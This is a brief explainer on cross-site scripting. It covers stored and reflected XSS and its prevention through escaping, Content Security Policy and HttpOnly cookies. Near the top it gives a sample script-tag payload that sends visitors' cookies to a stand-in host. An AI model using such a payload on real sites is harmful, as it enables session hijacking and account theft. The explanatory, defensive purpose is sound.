# Cross-Site Scripting (XSS)

> _2026-12-09_ | Category: **security**

Injecting malicious scripts into browsers.

Attacker submits a comment: `<script>fetch('http://hacker.com/?cookie='+document.cookie)</script>`
If the site displays this comment without escaping it, the browser runs the script and steals session cookies of anyone viewing the comment!

**Stored XSS**: Saved in DB (like comments).
**Reflected XSS**: Sent in URL and reflected back.

**Prevention**:
1. **Escape output**: Convert `<` to `&lt;`. Frameworks like React/Angular do this by default!
2. **Content Security Policy (CSP)**: HTTP header that restricts where scripts can load from.
3. **HttpOnly Cookies**: Prevents JavaScript (`document.cookie`) from accessing session cookies.
